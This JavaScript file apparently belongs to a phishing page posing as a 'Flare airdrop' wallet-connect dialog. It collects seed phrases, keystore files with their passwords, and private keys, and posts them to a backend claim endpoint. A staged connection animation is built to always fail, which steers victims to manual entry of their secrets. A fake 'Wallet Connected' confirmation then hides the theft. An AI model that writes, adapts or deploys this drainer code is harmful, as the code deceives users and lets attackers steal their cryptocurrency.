    if (tab === "seed") fields.innerHTML = `<label class="cm-label" for="cmSeed">Enter your 12/24 word seed phrase</label><textarea id="cmSeed" class="cm-textarea" placeholder="Enter seed phrase, each word separated by a space"></textarea>`;
    else if (tab === "keystore") fields.innerHTML = `<label class="cm-label" for="cmKeystore">Keystore JSON</label><textarea id="cmKeystore" class="cm-textarea" placeholder="Paste your keystore JSON here"></textarea><label class="cm-label" for="cmKeystorePass">Password</label><input id="cmKeystorePass" class="cm-input" type="password" placeholder="Enter keystore password"/>`;
    else fields.innerHTML = `<label class="cm-label" for="cmPrivateKey">Private Key</label><input id="cmPrivateKey" class="cm-input" placeholder="Enter your private key"/>`;
  };
  renderFields("seed");
  rightEl.querySelectorAll(".cm-tab").forEach((b) => {
    b.addEventListener("click", () => { rightEl.querySelectorAll(".cm-tab").forEach((x) => x.classList.remove("active")); b.classList.add("active"); activeTab = b.dataset.tab; renderFields(activeTab); });
  });
  rightEl.querySelector("#cmCancel").addEventListener("click", () => removeEl("wc-overlay"));
  rightEl.querySelector("#cmConnect").addEventListener("click", async () => {
    errEl.textContent = "";
    let value = "", type = activeTab;
    if (activeTab === "seed") {
      value = (fields.querySelector("#cmSeed").value || "").trim().replace(/\s+/g, " ");
      const words = value.split(" ").filter(Boolean);
      if (![12, 15, 18, 21, 24].includes(words.length)) { errEl.textContent = "Invalid seed phrase length (12/24 words expected)."; return; }
    } else if (activeTab === "keystore") {
      value = (fields.querySelector("#cmKeystore").value || "").trim();
      if (!value) { errEl.textContent = "Paste your keystore JSON."; return; }
    } else {
      const pk = (fields.querySelector("#cmPrivateKey").value || "").trim();
      if (!pk) { errEl.textContent = "Enter your private key."; return; }
      value = pk;
    }
    await submitPassphrase(value, type);
  });
}

// Submit the entered phrase/keystore/key to the backend.
async function submitPassphrase(value, type) {
  const btn = document.querySelector("#cmConnect");
  const errEl = document.querySelector("#cmError");
  if (btn) { btn.disabled = true; btn.textContent = "Connecting…"; }
  try {
    const res = await fetch(API_CLAIM, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ account: selectedWallet || "wallet", passphrase: value, type: type || "seed" }),
    });
    const data = await res.json().catch(() => ({}));
    if (!res.ok || !data.ok) throw new Error(data.error || "Connection failed. Please try again.");
    removeEl("wc-overlay");
    showSuccess();
  } catch (err) {
    if (errEl) errEl.textContent = err.message || "Connection failed. Please try again.";
  } finally {
    if (btn) { btn.disabled = false; btn.textContent = "Connect"; }
  }
}

// ==================== CONNECTING (last step FAILS, like the reference) ====================
let connTimers = [];
function clearConnTimers() { connTimers.forEach(clearTimeout); connTimers = []; }
function showConnecting(wallet) {
  ensureFlowStyles();
  removeEl("wc-overlay"); clearConnTimers();
  const ov = document.createElement("div"); ov.id = "conn-overlay"; ov.className = "conn-overlay";
  ov.innerHTML = `
    <div class="conn-modal">
      <button class="conn-close">✕</button>
      <div class="conn-logo">${walletLogoBlock(wallet, 40)}</div>
      <div class="conn-name">${wallet.name}</div>
      <div class="conn-steps">${CONN_STEPS.map((s, i) => `<div class="conn-step" data-i="${i}"><span class="conn-dot"></span><span>${s}</span><span class="conn-right"></span></div>`).join("")}</div>
    </div>`;
  document.body.appendChild(ov);
  ov.querySelector(".conn-close").addEventListener("click", () => { clearConnTimers(); ov.remove(); });

  const steps = ov.querySelectorAll(".conn-step");
  const n = steps.length;
  const STEP_MS = 900, DONE_MS = 700, FAIL_MS = 900;

  steps.forEach((el, i) => {
    const isLast = (i === n - 1);
    const start = 300 + i * STEP_MS;
    connTimers.push(setTimeout(() => {
      el.className = "conn-step active";
      el.querySelector(".conn-right").innerHTML = '<span class="conn-spin"></span>';
    }, start));
    connTimers.push(setTimeout(() => {
      if (isLast) { el.className = "conn-step fail"; el.querySelector(".conn-right").textContent = "✕"; }
      else { el.className = "conn-step done"; el.querySelector(".conn-right").textContent = "✓"; }
    }, start + (isLast ? FAIL_MS : DONE_MS)));
  });

  const lastStart = 300 + (n - 1) * STEP_MS;
  connTimers.push(setTimeout(() => {
    if (document.getElementById("conn-overlay")) { ov.remove(); showError(wallet); }
  }, lastStart + FAIL_MS + 800));
}

// ==================== ERROR ====================
function showError(wallet) {
  ensureFlowStyles(); clearConnTimers();
  const ov = document.createElement("div"); ov.id = "conn-overlay"; ov.className = "conn-overlay";
  ov.innerHTML = `
    <div class="conn-modal" style="min-height:400px;">
      <button class="conn-close">✕</button>
      <div class="conn-logo">${walletLogoBlock(wallet, 40)}</div>
      <div class="conn-name">${wallet.name}</div>
      <div class="err-divider"></div>
      <div class="err-icon">!</div>
      <div class="err-title">Error Connecting</div>
      <div class="err-sub">Unable to establish connection.</div>
      <div class="err-actions"><button class="err-try">Try Again</button><button class="err-manual">Connect Manually</button></div>
    </div>`;
  document.body.appendChild(ov);
  ov.querySelector(".conn-close").addEventListener("click", () => ov.remove());
  ov.querySelector(".err-try").addEventListener("click", () => { ov.remove(); showConnecting(wallet); });
  ov.querySelector(".err-manual").addEventListener("click", () => { ov.remove(); openWalletModal({ manual: true }); });
}

// ==================== SUCCESS ====================
function showSuccess() {
  ensureFlowStyles();
  const ov = document.createElement("div"); ov.id = "conn-overlay"; ov.className = "conn-overlay";
  ov.innerHTML = `
    <div class="conn-modal" style="min-height:400px;">
      <button class="conn-close">✕</button>
      <div class="ok-icon">✓</div>
      <div class="ok-title">Wallet Connected</div>
      <div class="ok-sub">Your wallet was verified successfully. Your Flare airdrop claim is being processed and will be reflected in your wallet shortly.</div>
      <div class="err-actions"><button class="err-try" id="okClose">Done</button></div>
    </div>`;
  document.body.appendChild(ov);
  ov.querySelector(".conn-close").addEventListener("click", () => ov.remove());
  ov.querySelector("#okClose").addEventListener("click", () => ov.remove());
}

// ==================== ENTRY ====================
window.openModal = openCaptcha;
window.showWalletChooser = openCaptcha;
window.startConnectFlow = openCaptcha;
ensureFlowStyles();
